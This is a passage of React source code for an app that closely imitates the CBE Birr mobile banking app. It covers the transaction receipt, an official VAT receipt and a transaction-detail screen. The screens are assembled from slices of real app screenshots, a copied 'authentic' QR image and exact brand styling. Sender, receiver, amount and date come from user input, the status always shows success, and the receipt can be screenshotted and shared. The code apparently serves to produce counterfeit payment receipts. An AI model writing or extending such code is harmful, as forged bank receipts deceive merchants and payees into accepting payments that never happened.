                            width: '29.3%',
                            height: sliceHeightPct(6.0, 1527, 797),
                            fontSize: 'calc(3.0 * var(--cbe-u))',
                          }}
                          className="bg-[#8b278e] rounded-[calc(2.6*var(--cbe-u))] flex items-center justify-center text-white font-bold shadow-md pointer-events-none z-15"
                        >
                          Next
                        </div>
                      )}

                      <button
                        type="button"
                        onClick={handleProceedToTransferSubmit}
                        disabled={transferPin.length < 4}
                        style={{
                          position: 'absolute',
                          top: sliceTopPct(92.8, 1527, 730, 797),
                          left: '67.9%',
                          width: '29.3%',
                          height: sliceHeightPct(6.0, 1527, 797),
                        }}
                        className={`z-20 border-0 outline-none rounded-xl transition-all ${
                          (((realCbeTransferEnabled && transferSource === 'cbe_account') ||
                            (realPhoneTransferEnabled && transferSource === 'phone_number'))
                            ? transferPin.length >= 4 && transferPin.length <= 6
                            : transferPin.length === 4)
                            ? 'cursor-pointer active:scale-95'
                            : 'cursor-not-allowed opacity-0'
                        }`}
                        aria-label="Next"
                      />
                    </PngSlice>
                  </div>
                </div>
              )}
            </motion.div>
          )}

          {/* STEP 8: CBE TRANSACTION RECEIPT SCREEN */}
          {currentStep === 8 && (
            <motion.div
              key="step-8-receipt"
              ref={step8ReceiptRef}
              initial={{ opacity: 0 }}
              animate={{ opacity: 1 }}
              exit={{ opacity: 0 }}
              transition={{ duration: 0.06, ease: 'easeOut' }}
              className="absolute inset-0 w-full h-full bg-[#ffffff] flex flex-col overflow-hidden select-none"
            >
              <div
                className="w-full h-full overflow-y-auto overflow-x-hidden bg-white"
                style={{ scrollbarWidth: 'none', msOverflowStyle: 'none' }}
              >
                <div className="min-h-full w-full flex flex-col justify-between bg-white">
                  <PngSlice
                    src="/screens/receipt_page.png"
                    alt="CBEBirr Transaction Receipt Header"
                    naturalWidth={720}
                    naturalHeight={1527}
                    sliceY={0}
                    sliceHeight={1035}
                  >
                    {/* Hotspot: Top-Right Circular QR Icon -> Captures untouched full-screen screenshot of the receipt */}
                    <button
                      type="button"
                      onClick={handleCaptureReceiptScreenshot}
                      style={{
                        position: 'absolute',
                        top: sliceTopPct(1.8, 1527, 0, 1035),
                        left: '84.2%',
                        width: '11.8%',
                        height: sliceHeightPct(5.4, 1527, 1035),
                      }}
                      aria-label="Capture Full Screen Receipt Screenshot"
                      title="Screenshot Receipt"
                      className="cursor-pointer bg-transparent border-0 outline-none active:scale-95 active:bg-white/15 transition-all z-30 rounded-full"
                    />

                    {/* Center Receipt Badge: Alternates cleanly every 10s via circular splash between CBE Birr Plus & Checkmark */}
                    <ReceiptBadgeSwap
                      style={{
                        position: 'absolute',
                        top: sliceTopPct(10.8055, 1527, 0, 1035),
                        left: '40.6944%',
                        width: '18.3333%',
                        height: sliceHeightPct(8.6444, 1527, 1035),
                        zIndex: 15,
                      }}
                    />

                    {/* Unified Transaction Summary + QR Card Overlay (scales proportionally with frame width, zero clipping at any system font size) */}
                    <div
                      style={{
                        position: 'absolute',
                        top: sliceTopPct(23.4, 1527, 0, 1035),
                        left: '6.8%',
                        width: '86.4%',
                        height: sliceHeightPct(31.0, 1527, 1035),
                        backgroundColor: '#eeeeee',
                        WebkitTextSizeAdjust: '100%',
                        textSizeAdjust: '100%',
                      }}
                      className="pointer-events-none z-10 select-none flex flex-col justify-between"
                    >
                      <div
                        style={{
                          fontSize: 'calc(3.35 * var(--cbe-u))',
                          lineHeight: 1.38,
                          paddingLeft: '3.8%',
                          paddingRight: '3.8%',
                          paddingTop: '1.0%',
                        }}
                        className="text-[#1a1a1a] font-normal shrink-0"
                      >
                        <p className="m-0">
                          <span>ETB </span>
                          <span className="font-bold">
                            {transferSource === 'phone_number'
                              ? (phoneSendAmount ? parseFloat(phoneSendAmount).toLocaleString('en-US', { minimumFractionDigits: 2 }) : '10.00')
                              : transferSource === 'other_banks'
                              ? (bankAmount ? parseFloat(bankAmount).toLocaleString('en-US', { minimumFractionDigits: 2 }) : '10.00')
                              : transferSource === 'other_wallets'
                              ? (walletAmount ? parseFloat(walletAmount).toLocaleString('en-US', { minimumFractionDigits: 2 }) : '10.00')
                              : (sendAmount ? parseFloat(sendAmount).toLocaleString('en-US', { minimumFractionDigits: 2 }) : (selectedTx?.amount ? parseFloat(String(selectedTx.amount)).toFixed(2) : '10.00'))}
                          </span>
                          <span> has been debited from </span>
                          <span className="font-bold">{userName || 'CBEBirr Customer'}</span>
                          <span> for </span>
                          <span className="font-bold">
                            {transferSource === 'phone_number'
                              ? (phoneReceiverName || '')
                              : transferSource === 'other_banks'
                              ? (bankReceiverName || '')
                              : transferSource === 'other_wallets'
                              ? (walletReceiverName || '')
                              : (displayReceiverName || '')}
                          </span>
                          <span> on </span>
                          <span className="font-bold">{transactionDate}</span>
                          <span> with transaction ID: </span>
                          <span className="font-bold">{transactionRef || selectedTx?.ref || '-'}</span>
                          <span> via CBEBirr mobile app&apos;s </span>
                          <span className="font-bold">
                            {transferSource === 'other_banks'
                              ? (selectedBank ? `Transfer to ${selectedBank.name}` : 'Transfer to Other Bank')
                              : transferSource === 'other_wallets'
                              ? 'Wallet Transfer'
                              : transferSource === 'phone_number'
                              ? 'Wallet Transfer'
                              : 'Transfer to CBE Bank Account'}
                          </span>
                          <span>.</span>
                        </p>
                      </div>

                      {/* Exact 33x33 Version 4 CBE Styled QR centered cleanly below summary text */}
                      <div className="flex-1 min-h-0 w-full flex items-center justify-center pt-[2%] pb-[1.5%]">
                        {/* eslint-disable-next-line @next/next/no-img-element */}
                        <img
                          src={receiptQrDataUrl || '/assets/cbe_authentic_receipt_qr_exact.png'}
                          alt="Transaction Receipt QR Code"
                          style={{
                            maxHeight: '94%',
                            maxWidth: '46%',
                            aspectRatio: '1 / 1',
                            pointerEvents: 'none',
                          }}
                          className="h-full w-auto object-contain select-none block"
                          draggable={false}
                        />
                      </div>
                    </div>

                    {/* Hotspot on receipt preview card / QR area: Tapping shows 3s CBE loading then opens Step 9 Official Receipt */}
                    <button
                      type="button"
                      onClick={() => openOfficialReceiptWithLoading(8)}
                      style={{
                        position: 'absolute',
                        top: sliceTopPct(23.0, 1527, 0, 1035),
                        left: '8.0%',
                        width: '84.0%',
                        height: sliceHeightPct(44.5, 1527, 1035),
                      }}
                      aria-label="View Official Receipt"
                      className="cursor-pointer bg-transparent border-0 outline-none z-20 active:opacity-80 transition-opacity"
                    />
                  </PngSlice>

                  <div className="flex-1 min-h-0 w-full bg-white" />

                  <PngSlice
                    src="/screens/receipt_page.png"
                    alt="CBEBirr Transaction Receipt Actions"
                    naturalWidth={720}
                    naturalHeight={1527}
                    sliceY={1285}
                    sliceHeight={242}
                  >
                    {/* Hotspot: Receipt button -> Shows 3s CBE loading then opens Step 9 Official Receipt Page */}
                    <button
                      type="button"
                      onClick={() => openOfficialReceiptWithLoading(8)}
                      style={{
                        position: 'absolute',
                        top: sliceTopPct(84.2, 1527, 1285, 242),
                        left: '16.0%',
                        width: '18.0%',
                        height: sliceHeightPct(6.5, 1527, 242),
                      }}
                      aria-label="View Official Receipt"
                      className="cursor-pointer bg-transparent border-0 outline-none active:opacity-50 transition-opacity z-20 rounded-xl"
                    />

                    {/* Hotspot: Download button */}
                    <button
                      type="button"
                      onClick={handleDownloadReceipt}
                      style={{
                        position: 'absolute',
                        top: sliceTopPct(84.2, 1527, 1285, 242),
                        left: '41.0%',
                        width: '18.0%',
                        height: sliceHeightPct(6.5, 1527, 242),
                      }}
                      aria-label="Download Receipt"
                      className="cursor-pointer bg-transparent border-0 outline-none active:opacity-50 transition-opacity z-20 rounded-xl"
                    />

                    {/* Hotspot: Share button */}
                    <button
                      type="button"
                      onClick={handleShareReceipt}
                      style={{
                        position: 'absolute',
                        top: sliceTopPct(84.2, 1527, 1285, 242),
                        left: '66.0%',
                        width: '18.0%',
                        height: sliceHeightPct(6.5, 1527, 242),
                      }}
                      aria-label="Share Receipt"
                      className="cursor-pointer bg-transparent border-0 outline-none active:opacity-50 transition-opacity z-20 rounded-xl"
                    />

                    {/* Hotspot: Back to Home button (Left bottom) */}
                    <button
                      type="button"
                      onClick={() => {
                        cancelOfficialReceiptLoading();
                        setReceiverAccount('');
                        setSendAmount('');
                        setSendReason('');
                        setTransferPin('');
                        setTransferError('');
                        setSelectedWallet(null);
                        setWalletAccountNumber('');
                        setWalletReceiverName('');
                        setWalletAmount('');
                        setWalletReason('');
                        setWalletTransferError('');
                        hasTriggeredUssdForWalletRef.current = false;
                        hasResolvedWalletUssdNameRef.current = false;
                        setCurrentStep(4);
                      }}
                      style={{
                        position: 'absolute',
                        top: sliceTopPct(92.0, 1527, 1285, 242),
                        left: '6.8%',
                        width: '41.5%',
                        height: sliceHeightPct(5.8, 1527, 242),
                      }}
                      aria-label="Back to home"
                      className="cursor-pointer bg-transparent border-0 outline-none active:opacity-60 transition-opacity z-20 rounded-2xl"
                    />

                    {/* Hotspot: Close button (Right bottom) */}
                    <button
                      type="button"
                      onClick={() => {
                        cancelOfficialReceiptLoading();
                        setReceiverAccount('');
                        setSendAmount('');
                        setSendReason('');
                        setTransferPin('');
                        setTransferError('');
                        setSelectedWallet(null);
                        setWalletAccountNumber('');
                        setWalletReceiverName('');
                        setWalletAmount('');
                        setWalletReason('');
                        setWalletTransferError('');
                        hasTriggeredUssdForWalletRef.current = false;
                        hasResolvedWalletUssdNameRef.current = false;
                        setCurrentStep(4);
                      }}
                      style={{
                        position: 'absolute',
                        top: sliceTopPct(92.0, 1527, 1285, 242),
                        left: '51.7%',
                        width: '41.5%',
                        height: sliceHeightPct(5.8, 1527, 242),
                      }}
                      aria-label="Close"
                      className="cursor-pointer bg-transparent border-0 outline-none active:opacity-60 transition-opacity z-20 rounded-2xl"
                    />
                  </PngSlice>
                </div>
              </div>

              {/* CBE Birr 3-Second Loading Box before opening Official Receipt */}
              <AnimatePresence>
                {isOpeningOfficialReceipt && (
                  <div className="absolute inset-0 z-50 flex items-center justify-center pointer-events-auto">
                    <motion.div
                      key="official-receipt-loading-popup"
                      initial={{ opacity: 0, scale: 0.94 }}
                      animate={{ opacity: 1, scale: 1 }}
                      exit={{ opacity: 0, scale: 0.94 }}
                      transition={{ duration: 0.16 }}
                      style={{
                        width: 'calc(24.31 * var(--cbe-u))',
                        aspectRatio: '175 / 127',
                      }}
                      className="bg-white rounded-2xl shadow-[0_4px_24px_rgba(0,0,0,0.18)] border border-black/[0.04] flex items-center justify-center"
                    >
                      <div className="relative w-[calc(10*var(--cbe-u))] h-[calc(10*var(--cbe-u))] flex items-center justify-center pointer-events-none select-none">
                        <CBEAuthenticSpinner cssSize="100%" color="#8b278e" speed={0.95} />
                      </div>
                    </motion.div>
                  </div>
                )}
              </AnimatePresence>

              {/* Action Toast Feedback */}
              {receiptToast && (
                <div
                  style={{
                    position: 'absolute',
                    bottom: '9.5%',
                    left: '10.0%',
                    width: '80.0%',
                    fontSize: 'calc(2.6 * var(--cbe-u))',
                    backgroundColor: 'rgba(0, 0, 0, 0.8)',
                  }}
                  className="z-30 text-center font-semibold text-white bg-black/80 py-2 px-3 rounded-full shadow-lg backdrop-blur-xs animate-fade-in"
                >
                  {receiptToast}
                </div>
              )}

              {/* Web Preview Only: Floating Screenshot Thumbnail + Full Preview Modal (captured cleanly beforehand with zero overlays) */}
              {capturedScreenshotPreviewUrl && (
                <div className="absolute bottom-[10.5%] left-[4%] z-40 flex flex-col items-start gap-1.5">
                  <div className="relative bg-white p-1 rounded-xl shadow-2xl border border-slate-300 w-[calc(22*var(--cbe-u))]">
                    <button
                      type="button"
                      onClick={() => setCapturedScreenshotPreviewUrl('')}
                      aria-label="Close Screenshot Thumbnail"
                      className="absolute -top-2 -right-2 w-5 h-5 rounded-full bg-black/80 text-white flex items-center justify-center shadow-md cursor-pointer"
                    >
                      <X className="w-3 h-3" />
                    </button>
                    <button
                      type="button"
                      onClick={() => setIsViewingCapturedScreenshot(true)}
                      className="block w-full rounded-lg overflow-hidden cursor-pointer border-0 p-0 bg-transparent"
                      title="Tap to view full screenshot"
                    >
                      {/* eslint-disable-next-line @next/next/no-img-element */}
                      <img
                        src={capturedScreenshotPreviewUrl}
                        alt="Captured Full-Screen Receipt Screenshot"
                        className="w-full h-auto block rounded-lg"
                      />
                    </button>
                  </div>
                </div>
              )}

              {isViewingCapturedScreenshot && capturedScreenshotPreviewUrl && (
                <div style={{ backgroundColor: 'rgba(0, 0, 0, 0.9)' }} className="absolute inset-0 z-50 bg-black/90 flex flex-col items-center justify-center p-3">
                  <div className="w-full flex items-center justify-between text-white mb-2 px-1">
                    <span className="text-[length:calc(2.8*var(--cbe-u))] font-semibold truncate pr-2">
                      {capturedScreenshotFileName || 'Screenshot'}
                    </span>
                    <div className="flex items-center gap-2 shrink-0">
                      <a
                        href={capturedScreenshotPreviewUrl}
                        download={capturedScreenshotFileName || 'Screenshot_CBEBirr.png'}
                        className="px-2.5 py-1 rounded-lg bg-[#7a1c7d] text-white text-[length:calc(2.5*var(--cbe-u))] font-bold flex items-center gap-1"
                      >
                        <Download className="w-3.5 h-3.5" />
                        <span>Save</span>
                      </a>
                      <button
                        type="button"
                        onClick={() => setIsViewingCapturedScreenshot(false)}
                        className="p-1 rounded-full bg-white/15 text-white cursor-pointer"
                        aria-label="Close Preview"
                      >
                        <X className="w-4 h-4" />
                      </button>
                    </div>
                  </div>
                  <div className="flex-1 min-h-0 w-full flex items-center justify-center overflow-hidden">
                    {/* eslint-disable-next-line @next/next/no-img-element */}
                    <img
                      src={capturedScreenshotPreviewUrl}
                      alt="Full Receipt Screenshot"
                      className="max-w-full max-h-full object-contain rounded-lg shadow-2xl"
                    />
                  </div>
                </div>
              )}
            </motion.div>
          )}

          {/* STEP 9: OFFICIAL RECEIPT SCREEN (VAT Invoice / Customer Receipt) */}
          {currentStep === 9 && (
            <motion.div
              key="step-9-official-receipt"
              initial={{ opacity: 0 }}
              animate={{ opacity: 1 }}
              exit={{ opacity: 0 }}
              transition={{ duration: 0.06, ease: 'easeOut' }}
              className="absolute inset-0 w-full h-full bg-[#f3edf7] flex flex-col overflow-hidden select-none"
            >
              {/* 1. TOP APP BAR: CBE Signature Purple Header with Back, Title & Quick Action Icons */}
              <div className="shrink-0 w-full bg-[#7a1c7d] text-white px-3.5 py-3 flex items-center justify-between shadow-md z-30">
                <div className="flex items-center space-x-2.5">
                  <button
                    type="button"
                    onClick={() => setCurrentStep(officialReceiptBackStep || 8)}
                    className="p-1.5 -ml-1 rounded-full hover:bg-white/20 active:bg-white/30 transition-colors cursor-pointer text-white flex items-center justify-center"
                    aria-label="Back"
                  >
                    <ArrowLeft className="w-5 h-5" />
                  </button>
                  <div>
                    <h2 className="text-[length:calc(3.15*var(--cbe-u))] font-bold leading-tight tracking-wide">
                      Official Receipt
                    </h2>
                    <p className="text-[length:calc(2.15*var(--cbe-u))] text-purple-200 leading-tight">
                      CBEBirr VAT Invoice / Customer Receipt
                    </p>
                  </div>
                </div>

                {/* Top quick action buttons */}
                <div className="flex items-center space-x-1">
                  <button
                    type="button"
                    onClick={handleShareReceipt}
                    title="Share Receipt"
                    className="p-1.5 rounded-full hover:bg-white/20 active:bg-white/30 transition-colors text-white cursor-pointer"
                  >
                    <Share2 className="w-4 h-4" />
                  </button>
                  <button
                    type="button"
                    onClick={() => {
                      if (typeof window !== 'undefined') window.print();
                    }}
                    title="Print Receipt"
                    className="p-1.5 rounded-full hover:bg-white/20 active:bg-white/30 transition-colors text-white cursor-pointer"
                  >
                    <Printer className="w-4 h-4" />
                  </button>
                </div>
              </div>

              {/* 2. DOCUMENT VIEWER AREA (Scrollable & Finger Pinch-to-Zoom Document Presentation) */}
              <PinchZoomContainer
                resetKey={`${currentStep}-${selectedTx?.id || transactionRef}`}
                className="flex-1 w-full overflow-y-auto overflow-x-hidden p-2 sm:p-2.5 flex flex-col items-center justify-start bg-[#ece7ef]"
                contentClassName="w-full bg-white rounded-md shadow-md border border-slate-300 overflow-hidden relative"
              >
                  {(() => {
                      const activeTx = selectedTx || (transactions.length > 0 ? transactions[0] : null);
                      const isPhoneTx = Boolean(
                        (activeTx?.account && (activeTx.account.startsWith('09') || activeTx.account.startsWith('07') || activeTx.creditAccountType?.includes('E-money'))) ||
                        transferSource === 'phone_number'
                      );
                      const activeRef = activeTx?.ref || activeTx?.orderId || transactionRef || '-';
                      const activeOrderId = activeTx?.orderId || activeTx?.ref || transactionRef || '-';
                      const activeDate = activeTx?.date || transactionIsoDate || transactionDate || '-';
                      const activeCustomerName = userName ? userName.toUpperCase() : 'CBEBIRR CUSTOMER';
                      const activeSenderAcc = userAccount || phoneNumber || '';
                      const activeDebitAcc = activeSenderAcc ? `${activeSenderAcc} - ${activeCustomerName}` : activeCustomerName;
                      const activeRecAcc = activeTx?.account || (isPhoneTx ? phoneReceiverNumber : receiverAccount) || '-';
                      const activeReceiverName = activeTx?.receiverName ?? (isPhoneTx ? phoneReceiverName : displayReceiverName) ?? '';
                      const resolvedDestBank =
                        activeTx?.bank ||
                        (transferSource === 'other_banks' ? selectedBank?.name : (transferSource === 'other_wallets' ? selectedWallet?.name : undefined));
                      const activeCreditAccType = activeTx?.creditAccountType
                        ? activeTx.creditAccountType.replace(/\s+Account$/i, (m) =>
                            resolvedDestBank ? '' : m
                          )
                        : (resolvedDestBank
                          ? resolvedDestBank
                          : (isPhoneTx ? 'Customer E-money Account' : 'CBE Bank Account'));

                      const rawAmt = parseFloat(
                        activeTx?.amount
                          ? String(activeTx.amount)
                          : (isPhoneTx ? (phoneSendAmount || '10.00') : (sendAmount || '10.00'))
                      ) || 10.00;

                      const isOther =
                        Boolean(resolvedDestBank) ||
                        Boolean(activeTx?.serviceCharge && parseFloat(String(activeTx.serviceCharge)) > 0) ||
                        transferSource === 'other_banks' ||
                        transferSource === 'other_wallets';

                      let feeData: { serviceCharge: string; vat: string; totalPaid: string; totalPaidNum: number } | null = null;
                      if (isOther) {
                        if (activeTx?.serviceCharge && parseFloat(String(activeTx.serviceCharge)) > 0) {
                          const sc = parseFloat(String(activeTx.serviceCharge));
                          const v = activeTx.vat ? parseFloat(String(activeTx.vat)) : +(sc * 0.15).toFixed(5);
                          const td = activeTx.totalPaidAmount ? parseFloat(String(activeTx.totalPaidAmount)) : +(rawAmt + sc + v).toFixed(2);
                          feeData = {
                            serviceCharge: sc.toString(),
                            vat: v.toString(),
                            totalPaid: td.toFixed(2),
                            totalPaidNum: td,
                          };
                        } else if (transactionServiceCharge > 0) {
                          feeData = {
                            serviceCharge: transactionServiceCharge.toString(),
                            vat: transactionVat.toString(),
                            totalPaid: (transactionTotalDeductions || (rawAmt + transactionServiceCharge + transactionVat)).toFixed(2),
                            totalPaidNum: transactionTotalDeductions || (rawAmt + transactionServiceCharge + transactionVat),
                          };
                        } else {
                          const calc = calculateTransferFees(rawAmt);
                          feeData = {
                            serviceCharge: calc.serviceCharge.toString(),
                            vat: calc.taxAmount.toString(),
                            totalPaid: calc.totalDeductions.toFixed(2),
                            totalPaidNum: calc.totalDeductions,
                          };
                        }
                      }

                      const displayAmt = rawAmt.toFixed(2);
                      const rawSc = feeData ? parseFloat(feeData.serviceCharge) : 0;
                      const formattedServiceCharge = isNaN(rawSc) || rawSc <= 0
                        ? '0.00'
                        : (rawSc >= 0.005 && rawSc < 0.01 ? '0.01' : rawSc.toFixed(2));
                      const rawVat = feeData ? parseFloat(feeData.vat) : 0;
                      const formattedVat = isNaN(rawVat) || rawVat <= 0 ? '0.00' : rawVat.toFixed(2);
                      const rawTotal = feeData ? parseFloat(feeData.totalPaid) : rawAmt;
                      const displayTotalPaid = isNaN(rawTotal) ? displayAmt : rawTotal.toFixed(2);
                      // Strictly convert ONLY the actual transfer amount (excluding transaction fees & VAT)
                      const displayWords = formatAmountInWords(rawAmt);

                      const activeReason = activeTx?.reason
                        || (resolvedDestBank ? 'Customer transfer to other banks via IPS' : null)
                        || (activeTx?.title
                          ? (activeTx.title === 'Bank Transfer' || activeTx.title === 'Wallet Transfer' ? 'Customer transfer to other banks via IPS' : 'Customer transfer to CBE account')
                          : (isPhoneTx ? (phoneReason || 'Wallet Transfer') : (sendReason || 'Customer transfer to CBE account')));

                      return (
                        <OfficialReceiptDocumentSvg
                          id="official-vat-receipt-svg"
                          customerName={activeCustomerName}
                          debitAccount={activeDebitAcc}
                          creditAccount={`${activeRecAcc} - ${activeCreditAccType}`}
                          receiverName={activeReceiverName}
                          orderId={activeOrderId}
                          receiptNumber={activeRef}
                          transactionDate={formatReceiptDateDisplay(activeDate)}
                          amount={displayAmt}
                          serviceCharge={formattedServiceCharge}
                          disasterContribution="0.00"
                          vat={formattedVat}
                          tip="0.00"
                          totalPaidAmount={displayTotalPaid}
                          totalAmountInWords={displayWords}
                          paymentReason={activeReason}
                          referenceVal=""
                          qrDataUrl={officialReceiptQrDataUrl}
                          fontWeight="700"
                          softnessStdDev={0.28}
                        />
                      );
                    })()}
              </PinchZoomContainer>

              {/* Action Toast Feedback */}
              {receiptToast && (
                <div
                  style={{
                    position: 'absolute',
                    bottom: '12%',
                    left: '10%',
                    width: '80%',
                    fontSize: 'calc(2.6 * var(--cbe-u))',
                  }}
                  className="z-50 text-center font-semibold text-white bg-black/85 py-2 px-3 rounded-full shadow-xl backdrop-blur-xs"
                >
                  {receiptToast}
                </div>
              )}
            </motion.div>
          )}

          {/* STEP 10: TRANSACTION DETAIL SCREEN (Matching Screenshot_20261029-185412.png) */}
          {currentStep === 10 && (
            <motion.div
              key="step-10-transaction-detail"
              initial={{ opacity: 0 }}
              animate={{ opacity: 1 }}
              exit={{ opacity: 0 }}
              transition={{ duration: 0.06, ease: 'easeOut' }}
              className="absolute inset-0 w-full h-full bg-[#f8f7f9] flex flex-col overflow-hidden select-none"
            >
              {/* 1. Top App Bar - Authentic CBE Purple */}
              <div className="shrink-0 w-full bg-[#7a1c7d] text-white px-3.5 py-3 flex items-center justify-between shadow-md z-30 select-none">
                <div className="flex items-center space-x-2.5">
                  <button
                    type="button"
                    onClick={() => setCurrentStep(11)}
                    className="w-9 h-9 rounded-xl border border-white/30 flex items-center justify-center bg-transparent active:bg-white/10 text-white cursor-pointer transition-colors"
                    aria-label="Back to Recent Transactions"
                  >
                    <ArrowLeft className="w-5 h-5 text-white" />
                  </button>
                  <h2 className="text-[length:calc(3.2*var(--cbe-u))] font-bold text-white tracking-wide">
                    
                  </h2>
                </div>
                <div className="flex items-center space-x-2.5">
                  <Search className="w-5 h-5 text-white/90 cursor-pointer" />
                  <button
                    type="button"
                    onClick={openChangeLanguageScreen}
                    className="cursor-pointer text-white text-[length:calc(2.5*var(--cbe-u))] font-semibold tracking-wider hover:opacity-80 transition-opacity bg-white/10 px-1.5 py-0.5 rounded"
                    title="Change Language / ቋንቋ ይምረጡ"
                  >
                    {CBE_UI_TEXT.langBadge[appLang]}
                  </button>
                </div>
              </div>

              {/* 2. Scrollable Detail Fields List (All 13 fields from user screenshot) */}
              <div
                className="flex-1 w-full overflow-y-auto overflow-x-hidden bg-white sm:bg-[#f8f7f9] px-4 py-2 space-y-0 divide-y divide-gray-100"
                style={{
                  scrollbarWidth: 'none',
                  msOverflowStyle: 'none',
                  WebkitOverflowScrolling: 'touch',
                }}
              >
                {/* 1. Transaction ID */}
                <div className="py-2.5">
                  <p className="text-[length:calc(2.75*var(--cbe-u))] font-bold text-[#111827]">
                    Transaction ID
                  </p>
                  <p className="text-[length:calc(2.65*var(--cbe-u))] font-semibold text-[#7a1c7d] mt-0.5 font-mono">
                    {selectedTx?.ref || transactionRef || '-'}
                  </p>
                </div>

                {/* 2. Transaction Time */}
                <div className="py-2.5">
                  <p className="text-[length:calc(2.75*var(--cbe-u))] font-bold text-[#111827]">
                    Transaction Time
                  </p>
                  <p className="text-[length:calc(2.65*var(--cbe-u))] font-semibold text-[#7a1c7d] mt-0.5 font-mono">
                    {selectedTx?.date || transactionIsoDate || transactionDate || '-'}
                  </p>
                </div>

                {/* 3. Transaction Type */}
                <div className="py-2.5">
                  <p className="text-[length:calc(2.75*var(--cbe-u))] font-bold text-[#111827]">
                    Transaction Type
                  </p>
                  <p className="text-[length:calc(2.65*var(--cbe-u))] font-semibold text-[#7a1c7d] mt-0.5">
                    {selectedTx?.title || 'Send Money'}
                  </p>
                </div>

                {/* 4. Transaction Status */}
                <div className="py-2.5">
                  <p className="text-[length:calc(2.75*var(--cbe-u))] font-bold text-[#111827]">
                    Transaction Status
                  </p>
                  <p className="text-[length:calc(2.65*var(--cbe-u))] font-semibold text-[#7a1c7d] mt-0.5">
                    {selectedTx?.status || 'Completed'}
                  </p>
                </div>

                {/* 5. Debit Account Type */}
                <div className="py-2.5">
                  <p className="text-[length:calc(2.75*var(--cbe-u))] font-bold text-[#111827]">
                    Debit Account Type
                  </p>
                  <p className="text-[length:calc(2.65*var(--cbe-u))] font-semibold text-[#7a1c7d] mt-0.5">
                    {selectedTx?.debitAccountType || 'Customer E-money Account'}
                  </p>
                </div>

                {/* 6. Debit Party Mnemonic */}
                <div className="py-2.5">
                  <p className="text-[length:calc(2.75*var(--cbe-u))] font-bold text-[#111827]">
                    Debit Party Mnemonic
                  </p>
                  <p className="text-[length:calc(2.65*var(--cbe-u))] font-semibold text-[#7a1c7d] mt-0.5">
                    {selectedTx?.type === 'credit'
                      ? `${selectedTx.account || 'CBEBirr'}${selectedTx.receiverName ? ` - ${selectedTx.receiverName.toUpperCase()}` : ''}`
                      : ((userAccount || phoneNumber)
                        ? `${userAccount || phoneNumber} - ${(userName || 'CBEBIRR CUSTOMER').toUpperCase()}`
                        : (userName || 'CBEBIRR CUSTOMER').toUpperCase())}
                  </p>
                </div>

                {/* 7. Credit Account Type */}
                <div className="py-2.5">
                  <p className="text-[length:calc(2.75*var(--cbe-u))] font-bold text-[#111827]">
                    Credit Account Type
                  </p>
                  <p className="text-[length:calc(2.65*var(--cbe-u))] font-semibold text-[#7a1c7d] mt-0.5">
                    {selectedTx?.creditAccountType || 'CBE Bank Account'}
                  </p>
                </div>

                {/* 8. Credit Party Mnemonic */}
                <div className="py-2.5">
                  <p className="text-[length:calc(2.75*var(--cbe-u))] font-bold text-[#111827]">
                    Credit Party Mnemonic
                  </p>
                  <p className="text-[length:calc(2.65*var(--cbe-u))] font-semibold text-[#7a1c7d] mt-0.5 font-mono">
                    {(() => {
                      const acc = selectedTx?.type === 'credit'
                        ? (userAccount || phoneNumber || '-')
                        : (selectedTx?.account || receiverAccount || '-');
                      if (acc.length >= 8) {
                        return `${acc.slice(0, 4)}****${acc.slice(-4)}`;
                      }
                      return acc;
                    })()}
                  </p>
                </div>

                {/* 9. Amount */}
                <div className="py-2.5">
                  <p className="text-[length:calc(2.75*var(--cbe-u))] font-bold text-[#111827]">
                    Amount
                  </p>
                  <p className="text-[length:calc(2.65*var(--cbe-u))] font-semibold text-[#7a1c7d] mt-0.5 font-mono">
                    {typeof selectedTx?.amount === 'number'
                      ? selectedTx.amount.toFixed(2)
                      : parseFloat(selectedTx?.amount || sendAmount || '0').toFixed(2)}
                  </p>
                </div>

                {/* 10. Currency */}
                <div className="py-2.5">
                  <p className="text-[length:calc(2.75*var(--cbe-u))] font-bold text-[#111827]">
                    Currency
                  </p>
                  <p className="text-[length:calc(2.65*var(--cbe-u))] font-semibold text-[#7a1c7d] mt-0.5">
                    ETB
                  </p>
                </div>

                {/* 11. transfer successIndicator */}
                <div className="py-2.5">
                  <p className="text-[length:calc(2.75*var(--cbe-u))] font-bold text-[#111827]">
                    transfer successIndicator
                  </p>
                  <p className="text-[length:calc(2.65*var(--cbe-u))] font-semibold text-[#7a1c7d] mt-0.5">
                    Success
                  </p>
                </div>

                {/* 12. Receiver Name */}
                <div className="py-2.5">
                  <p className="text-[length:calc(2.75*var(--cbe-u))] font-bold text-[#111827]">
                    Receiver Name
                  </p>
                  <p className="text-[length:calc(2.65*var(--cbe-u))] font-semibold text-[#7a1c7d] mt-0.5">
                    {selectedTx?.type === 'credit'
                      ? (userName || 'CBEBIRR CUSTOMER').toUpperCase()
                      : (selectedTx?.receiverName || displayReceiverName || '-')}
                  </p>
                </div>

                {/* 13. Order Id */}
                <div className="py-2.5">
                  <p className="text-[length:calc(2.75*var(--cbe-u))] font-bold text-[#111827]">
                    Order Id
                  </p>
                  <p className="text-[length:calc(2.65*var(--cbe-u))] font-semibold text-[#7a1c7d] mt-0.5 font-mono">
                    {selectedTx?.orderId || selectedTx?.ref || transactionRef || '-'}
                  </p>
                </div>

                {/* Bottom spacer for floating button */}
                <div className="w-full h-28" />
              </div>

              {/* Floating "Get Receipt" Button at Bottom-Right (Opens Official Receipt per user request) */}
              <button
                type="button"
                onClick={() => {
                  const targetTx = selectedTx || (transactions.length > 0 ? transactions[0] : null);
                  if (targetTx) {
                    setSelectedTx(targetTx);
                    const amt = typeof targetTx.amount === 'number' ? targetTx.amount.toFixed(2) : String(targetTx.amount);
                    setSendAmount(amt);
                    setTransactionRef(targetTx.ref || targetTx.orderId || '');
                    setTransactionDate(targetTx.date);
                    setTransactionIsoDate(targetTx.date);
                    setReceiverAccount(targetTx.account || '');
                    setCustomVerifiedReceiverName(targetTx.receiverName || '');

                    if (targetTx.title?.includes('Wallet') || (targetTx.bank && ALL_WALLETS.some((w) => w.name === targetTx.bank))) {
                      setTransferSource('other_wallets');
                      const matchedW = ALL_WALLETS.find((w) => w.name === targetTx.bank);
                      if (matchedW) setSelectedWallet(matchedW);
                    } else if (targetTx.bank || targetTx.title === 'Bank Transfer') {
                      setTransferSource('other_banks');
                      const matchedB = ALL_BANKS.find((b) => b.name === targetTx.bank);
                      if (matchedB) setSelectedBank(matchedB);
                    } else if (targetTx.account && (targetTx.account.startsWith('09') || targetTx.account.startsWith('07') || targetTx.creditAccountType?.includes('E-money'))) {
                      setTransferSource('phone_number');
                      setPhoneReceiverNumber(targetTx.account);
